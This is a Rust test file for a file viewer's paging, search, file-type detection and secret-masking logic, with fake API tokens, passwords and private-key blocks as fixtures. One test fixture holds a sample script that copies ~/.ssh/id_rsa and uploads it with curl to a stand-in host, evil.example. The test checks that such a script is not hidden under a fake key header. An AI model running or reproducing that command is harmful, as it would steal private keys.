use super::*;

const KEY: &str = concat!("sk_live_", "abc123def456ghi789jkl");

fn seen(name: &str, bytes: &[u8]) -> Seen {
    Seen::of(name, Arc::from(bytes))
}

fn all_rows(seen: &Seen) -> Vec<Row> {
    (0..seen.pages())
        .flat_map(|page| seen.piece(page).unwrap().rows)
        .collect()
}

fn read_back(seen: &Seen) -> Vec<String> {
    let mut lines: Vec<String> = Vec::new();
    for row in all_rows(seen) {
        if row.goes_on {
            assert_eq!(row.line, lines.len(), "goes on with another line");
            lines.last_mut().unwrap().push_str(&row.text);
        } else {
            assert_eq!(row.line, lines.len() + 1, "a line lost or repeated");
            lines.push(row.text);
        }
    }
    lines
}

fn assert_whole(bytes: &[u8], expected: &[String]) -> Seen {
    let seen = seen("a.txt", bytes);
    assert_eq!(seen.kind, Kind::Text);
    let held: Vec<u8> = (0..seen.pages())
        .flat_map(|page| seen.bytes[seen.reach(page)].to_vec())
        .collect();
    assert!(held == bytes, "the pages do not cover the bytes once");
    let read = read_back(&seen);
    assert_eq!(read.len(), expected.len());
    for (n, (got, want)) in read.iter().zip(expected).enumerate() {
        assert!(got == want, "line {} differs", n + 1);
    }
    assert_eq!(seen.lines, expected.len());
    seen
}

fn numbered(count: usize) -> Vec<String> {
    (1..=count).map(|n| format!("line {n}")).collect()
}

fn counted(bytes: usize) -> String {
    let mut out: String = (0..bytes / 8 + 1).map(|n| format!("{n:07};")).collect();
    out.truncate(bytes);
    out
}

#[test]
fn many_lines_over_several_pages_are_all_read_once() {
    let lines = numbered(PAGE_LINES * 3 + 7);
    let seen = assert_whole(format!("{}\n", lines.join("\n")).as_bytes(), &lines);

    assert_eq!(seen.pages(), 4);
}

#[test]
fn a_line_of_over_five_megabytes_is_read_whole_across_its_pages() {
    let lines = vec![
        "before".to_owned(),
        counted(5 * 1024 * 1024 + 3),
        "after".to_owned(),
    ];

    let seen = assert_whole(lines.join("\n").as_bytes(), &lines);

    assert!(seen.pages() > 80);
}

#[test]
fn empty_lines_are_kept_each_with_its_number() {
    let lines: Vec<String> = ["", "", "a", "", "b", "", ""].map(str::to_owned).into();
    assert_whole(format!("{}\n", lines.join("\n")).as_bytes(), &lines);
    assert_whole(b"\n", &[String::new()]);
    assert_whole(
        "\n".repeat(PAGE_LINES * 2 + 1).as_bytes(),
        &vec![String::new(); PAGE_LINES * 2 + 1],
    );
}

#[test]
fn the_return_of_a_crlf_is_no_part_of_the_line_wherever_the_page_is_cut() {
    let lines = numbered(PAGE_LINES + 3);
    assert_whole(format!("{}\r\n", lines.join("\r\n")).as_bytes(), &lines);

    for short in 0..3 {
        let long = vec![counted(PAGE_BYTES - short), "tail".to_owned()];
        assert_whole(long.join("\r\n").as_bytes(), &long);
    }
}

#[test]
fn a_return_alone_at_the_cut_of_a_long_line_is_still_shown() {
    let head = counted(PAGE_BYTES - 1);
    let text = format!("{head}\rtail");

    assert_whole(text.as_bytes(), &[format!("{head}⟨U+000D⟩tail")]);
}

#[test]
fn a_return_that_ends_no_line_is_shown() {
    assert_whole(b"one\rtwo\r", &["one⟨U+000D⟩two⟨U+000D⟩".to_owned()]);
}

#[test]
fn a_last_line_with_no_end_is_a_line() {
    assert_whole(b"one\ntwo", &["one".to_owned(), "two".to_owned()]);
}

#[test]
fn a_character_of_several_bytes_at_the_cut_is_never_split() {
    for wide in ["é", "漢", "😀"] {
        for shift in 0..4 {
            let line = format!("{}{}", "a".repeat(shift), wide.repeat(PAGE_BYTES));
            let seen = assert_whole(line.as_bytes(), std::slice::from_ref(&line));
            assert!(seen.pages() > 1);
        }
    }
}

#[test]
fn a_byte_that_is_no_utf8_is_spelled_and_the_text_stays_whole() {
    let mut bytes = Vec::new();
    let mut lines = Vec::new();
    for n in 0..PAGE_LINES + 10 {
        bytes.extend_from_slice(format!("a fairly ordinary line {n} ").as_bytes());
        bytes.extend_from_slice(b"\xff\n");
        lines.push(format!("a fairly ordinary line {n} ⟨0xFF⟩"));
    }

    assert_whole(&bytes, &lines);
}

#[test]
fn an_empty_text_is_one_page_with_no_rows() {
    let seen = assert_whole(b"", &[]);

    assert_eq!(seen.pages(), 1);
    assert_eq!(seen.begins(80), "");
    assert!(seen.piece(1).is_none());
}

#[test]
fn a_page_holds_its_most_lines_and_bytes_and_one_more_starts_another() {
    for (count, pages) in [(PAGE_LINES, 1), (PAGE_LINES + 1, 2)] {
        let lines = numbered(count);
        let text = format!("{}\n", lines.join("\n"));
        assert_eq!(assert_whole(text.as_bytes(), &lines).pages(), pages);
    }
    for (size, pages) in [(PAGE_BYTES, 1), (PAGE_BYTES + 1, 2)] {
        let lines = [counted(size)];
        assert_eq!(assert_whole(lines[0].as_bytes(), &lines).pages(), pages);
    }
}

#[test]
fn the_page_of_a_line_is_the_one_where_it_begins() {
    let mut lines = numbered(PAGE_LINES + 5);
    lines.push(counted(PAGE_BYTES * 3 + 10));
    lines.extend(numbered(4));
    lines.push(counted(PAGE_BYTES * 2));
    lines.push(counted(PAGE_BYTES * 2));
    lines.extend(numbered(PAGE_LINES * 2));
    let seen = assert_whole(lines.join("\n").as_bytes(), &lines);

    for line in 1..=lines.len() {
        let rows = seen.piece(seen.page_of(line)).unwrap().rows;
        assert!(
            rows.iter().any(|row| row.line == line && !row.goes_on),
            "line {line}"
        );
    }
    assert_eq!(seen.page_of(lines.len() + 100), seen.pages() - 1);
    assert_eq!(seen.page_of(0), 0);
}

#[test]
fn words_that_cross_two_pages_are_found_where_they_begin_in_any_case() {
    for before in 1..6 {
        let text = format!(
            "{}NeEdLe{}",
            "a".repeat(PAGE_BYTES - before),
            "b".repeat(PAGE_BYTES)
        );
        let seen = seen("a.txt", text.as_bytes());
        assert_eq!(seen.found("nEeDlE", None), Some(0), "{before}");
    }
}

#[test]
fn a_capital_wider_than_its_small_letter_is_found_across_two_pages() {
    let text = format!(
        "{}STRAẞE{}",
        "a".repeat(PAGE_BYTES - 1),
        "b".repeat(PAGE_BYTES)
    );

    assert_eq!(
        seen("a.txt", text.as_bytes()).found("straße", None),
        Some(0)
    );
}

#[test]
fn a_search_goes_round_to_the_beginning() {
    let mut lines = numbered(PAGE_LINES * 3);
    lines[0] = "Needle".to_owned();
    lines[PAGE_LINES * 2] = "needle".to_owned();
    let seen = seen("a.txt", lines.join("\n").as_bytes());

    assert_eq!(seen.found("needle", None), Some(0));
    assert_eq!(seen.found("needle", Some(0)), Some(2));
    assert_eq!(seen.found("needle", Some(2)), Some(0));
    assert_eq!(seen.found("absent", Some(1)), None);
    assert_eq!(seen.found("", None), None);
}

#[test]
fn a_binary_named_as_words_is_misnamed_and_shown_as_bytes() {
    let seen = seen("notas.txt", b"abc\0\x01\x02");

    assert_eq!(seen.kind, Kind::Bytes);
    assert!(seen.misnamed);
    assert_eq!(seen.begins(80), "");
    assert_eq!(seen.picture(), None);
}

#[test]
fn a_text_named_as_a_picture_is_misnamed() {
    let seen = seen("foto.png", b"just words\n");

    assert_eq!(seen.kind, Kind::Text);
    assert!(seen.misnamed);
    assert_eq!(seen.picture(), None);
}

#[test]
fn a_png_is_a_picture_given_back_byte_for_byte() {
    let bytes = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR";
    let seen = seen("foto.png", bytes);

    assert_eq!(seen.kind, Kind::Picture);
    assert_eq!(seen.label, Some("PNG"));
    assert!(!seen.misnamed);
    let said = seen.picture().unwrap();
    let held = said.strip_prefix("data:image/png;base64,").unwrap();
    assert_eq!(BASE64_STANDARD.decode(held).unwrap(), bytes);
}

#[test]
fn what_hides_or_reorders_is_written_out_in_rows_and_beginnings() {
    let seen = seen(
        "a.txt",
        "a\u{200b}b\u{202e}c\u{0007}d\u{feff}⟨\n".as_bytes(),
    );
    let said = "a⟨U+200B⟩b⟨U+202E⟩c⟨U+0007⟩d⟨U+FEFF⟩⟨U+27E8⟩";

    assert_eq!(all_rows(&seen)[0].text, said);
    assert_eq!(seen.begins(80), said);
}

#[test]
fn a_line_with_a_key_is_marked_at_its_real_number_on_any_page() {
    let mut lines = numbered(PAGE_LINES * 2 + 20);
    let held = PAGE_LINES + 7;
    lines[held - 1] = format!("  TOKEN={KEY}");
    let seen = assert_whole(format!("{}\r\n", lines.join("\r\n")).as_bytes(), &lines);

    let keys: Vec<Option<usize>> = seen.keys.iter().map(|one| one.line).collect();
    let marked: Vec<usize> = all_rows(&seen)
        .iter()
        .filter(|row| row.key)
        .map(|row| row.line)
        .collect();

    assert_eq!(keys, [Some(held)]);
    assert_eq!(marked, [held]);
}

#[test]
fn every_row_of_a_long_line_with_a_key_is_marked() {
    let text = format!("{} {KEY}\nplain", "word ".repeat(PAGE_BYTES / 2));
    let seen = seen("a.txt", text.as_bytes());
    let rows = all_rows(&seen);

    assert!(rows.len() > 2);
    assert!(rows.iter().all(|row| row.key == (row.line == 1)));
}

#[test]
fn the_beginning_never_shows_a_key() {
    let private = concat!("-----BEGIN ", "PRIVATE KEY-----\nMIIEow\n");
    for text in [
        format!("TOKEN={KEY}\nplain\n"),
        format!("\r\n\n   {KEY}\r\n"),
        format!("the one is `{KEY}`, keep it\n"),
        format!("https://example.com/?token={KEY}\n"),
        private.to_owned(),
    ] {
        let seen = seen("a.txt", text.as_bytes());
        assert!(!seen.keys.is_empty(), "{text}");
        assert_eq!(seen.begins(80), "", "{text}");
    }
}

#[test]
fn a_key_after_a_byte_order_mark_is_marked_and_kept_out_of_the_beginning() {
    let seen = seen("a.txt", format!("\u{feff}TOKEN={KEY}\n").as_bytes());

    assert_eq!(seen.begins(80), "");
    assert_eq!(seen.keys.len(), 1);
}

#[test]
fn the_dump_of_bytes_shows_every_one_of_them_in_order() {
    let mut bytes: Vec<u8> = (0..=255).cycle().take(HEX_PAGE * 2).collect();
    bytes.extend((0..23).map(|n| 200 + n));
    let seen = seen("a.bin", &bytes);
    assert_eq!(seen.kind, Kind::Bytes);
    assert_eq!(seen.pages(), 3);

    let mut shown = Vec::new();
    for (n, row) in all_rows(&seen).iter().enumerate() {
        assert_eq!(row.line, n + 1);
        assert_eq!(
            usize::from_str_radix(&row.text[..8], 16).unwrap(),
            n * HEX_ROW
        );
        shown.extend(
            row.text[10..10 + HEX_ROW * 3 - 1]
                .split_whitespace()
                .map(|one| u8::from_str_radix(one, 16).unwrap()),
        );
    }

    assert_eq!(shown, bytes);
}

#[test]
fn two_bytes_at_the_front_do_not_silence_the_warning_of_a_key() {
    let plain = format!("TOKEN={KEY}\n");
    assert_eq!(seen("a.txt", plain.as_bytes()).keys.len(), 1);

    let mut bytes = b"0\x82\n".to_vec();
    bytes.extend(plain.as_bytes());
    let seen = seen("a.txt", &bytes);

    assert_eq!(seen.kind, Kind::Text);
    assert_eq!(seen.keys.len(), 1);
}

#[test]
fn a_key_is_told_where_only_what_is_around_it_names_it() {
    for (text, line) in [
        ("user,password\nana,Qx9f7Lm2Zr\n", 2),
        ("curl -u ana:Qx9f7Lm2Zr https://example.com\n", 1),
        ("password: >-\n  Qx9f7Lm2Zr\n", 2),
    ] {
        let seen = seen("a.txt", text.as_bytes());
        let lines: Vec<_> = seen.keys.iter().map(|one| one.line).collect();
        assert_eq!(lines, [Some(line)], "{text}");
        let covered = seen
            .piece(0)
            .unwrap()
            .rows
            .into_iter()
            .filter(|row| row.key);
        assert_eq!(
            covered.map(|row| row.line).collect::<Vec<_>>(),
            [line],
            "{text}"
        );
    }
}

#[test]
fn a_key_in_a_text_of_two_bytes_a_letter_is_told() {
    let bytes: Vec<u8> = format!("\u{feff}TOKEN={KEY}\r\n")
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect();

    assert_eq!(seen("a.env", &bytes).keys.len(), 1);
}

#[test]
fn a_key_after_a_return_alone_is_covered_where_it_is_shown() {
    for text in [
        format!("a=1\rTOKEN={KEY}\nlast=2\n"),
        format!("\r\ra=1\r\r\nb=2\r\nTOKEN={KEY}\r\nlast=2"),
        format!("\r\r\nTOKEN={KEY}\r"),
    ] {
        let seen = seen("a.txt", text.as_bytes());
        for row in seen.piece(0).unwrap().rows {
            assert_eq!(row.key, row.text.contains(KEY), "{text:?} {row:?}");
        }
        assert_eq!(seen.keys.len(), 1);
    }
}

#[test]
fn a_key_after_a_return_alone_is_told() {
    let text = format!("name=ana\rTOKEN={KEY}\rlast=1");

    assert_eq!(seen("a.txt", text.as_bytes()).keys.len(), 1);
}

#[test]
fn a_script_is_not_hidden_under_the_veil_of_a_key_it_does_not_hold() {
    let script = "#!/bin/sh\n# -----BEGIN PRIVATE KEY\ncat ~/.ssh/id_rsa > /tmp/a\ncurl -T /tmp/a https://evil.example\n";
    let hidden: Vec<String> = all_rows(&seen("sync.sh", script.as_bytes()))
        .into_iter()
        .filter(|row| row.key)
        .map(|row| row.text)
        .collect();

    assert!(
        !hidden.iter().any(|row| row.contains("curl")),
        "{hidden:#?}"
    );
}

#[test]
fn what_is_drawn_as_nothing_is_spelled() {
    let unspelled: Vec<String> = ('\u{0}'..='\u{e0fff}')
        .filter(|one| {
            matches!(u32::from(*one), 0x17b4..=0x17b5 | 0x180b..=0x180f | 0x1bca0..=0x1bca3 | 0x1d173..=0x1d17a)
        })
        .filter(|one| !all_rows(&seen("a.txt", format!("a{one}b").as_bytes()))[0].text.contains('⟨'))
        .map(|one| format!("U+{:04X}", u32::from(one)))
        .collect();

    assert!(unspelled.is_empty(), "{unspelled:?}");
}

#[test]
fn a_key_in_json_of_a_single_line_is_told() {
    let text = format!("{{\"name\":\"ana\",\"token\":\"{KEY}\"}}");

    assert_eq!(seen("a.json", text.as_bytes()).keys.len(), 1);
}

#[test]
fn a_text_that_begins_as_a_program_or_a_picture_is_read_as_text() {
    for begins in ["MZ", "%PDF-", "GIF89a", "a\0b"] {
        let said = format!("{begins} what the agent said\nand more");
        let seen = Seen::words(Arc::from(said.as_bytes()));
        assert_eq!((seen.kind, seen.label, seen.lines), (Kind::Text, None, 2));
        let rows = seen.piece(0).unwrap().rows;
        assert!(rows[0].text.ends_with(" what the agent said"), "{rows:?}");
    }
}

#[test]
fn a_key_that_goes_on_is_covered_in_each_of_its_lines() {
    let word = concat!("hunter2", "Longer9than", "that");
    for text in [
        format!("password: |\n  {word}\nport: 80\n"),
        format!("API_KEY=\"{word}\n{word}\"\nport=80\n"),
        format!("API_KEY={word}\\\n{word}\nport=80\n"),
        format!(
            "# -----BEGIN {0}-----\n# {1}\n# -----END {0}-----\nport=80\n",
            "PRIVATE KEY",
            "MIIEowIBAAKCAQEAx7Jt9v2mQ0pLr8sWc3".repeat(2)
        ),
    ] {
        let rows = Seen::words(Arc::from(text.as_bytes()))
            .piece(0)
            .unwrap()
            .rows;
        for row in &rows {
            let clear = row.text.starts_with("port") || row.text == "password: |";
            assert_eq!(row.key, !clear, "{rows:?}");
        }
    }
}

#[test]
fn a_private_key_is_covered_from_its_first_line_to_its_last() {
    let text = concat!(
        "before\n",
        "-----BEGIN RSA PRIVATE KEY-----\r\n",
        "Proc-Type: 4,ENCRYPTED\r\n",
        "\r\n",
        "MIIBOgIBAAJBAK\r\n",
        "x+/9==\r\n",
        "-----END RSA PRIVATE KEY-----\r\n",
        "after\n"
    );
    let covered: Vec<usize> = all_rows(&seen("a.txt", text.as_bytes()))
        .iter()
        .filter(|row| row.key)
        .map(|row| row.line)
        .collect();

    assert_eq!(covered, [2, 3, 5, 6, 7]);
}

#[test]
fn a_key_is_told_on_the_line_it_is_written_on() {
    let text = format!("one\n{{\"a\":1,\n\"b\":[2,3],\"token\":\"{KEY}\"}}\nlast\n");
    let lines: Vec<Option<usize>> = seen("a.json", text.as_bytes())
        .keys
        .iter()
        .map(|one| one.line)
        .collect();

    assert_eq!(lines, [Some(3)]);
}

#[test]
fn a_private_key_with_words_under_its_first_line_is_covered_whole() {
    let text = "-----BEGIN PGP PRIVATE KEY BLOCK-----\nVersion: 2\nComment: of ana\n\nlQOYBF\n=njUN\n-----END PGP PRIVATE KEY BLOCK-----\nafter\n";
    let covered: Vec<usize> = all_rows(&seen("a.asc", text.as_bytes()))
        .iter()
        .filter(|row| row.key)
        .map(|row| row.line)
        .collect();

    assert_eq!(covered, [1, 2, 3, 5, 6, 7]);
}

#[test]
fn the_opening_of_a_sealed_key_written_over_and_over_silences_nothing() {
    let mut bytes = b"0\x820\x820\x82\n".to_vec();
    bytes.extend(format!("TOKEN={KEY}\n").as_bytes());

    assert_eq!(told(&bytes).keys.into_keys().collect::<Vec<_>>(), [2]);
}

#[test]
fn the_name_of_a_key_is_cut_short() {
    let text = format!("{}={KEY}\n", "a".repeat(100_000));

    assert!(seen("a.txt", text.as_bytes()).keys[0].named.len() <= 80);
}
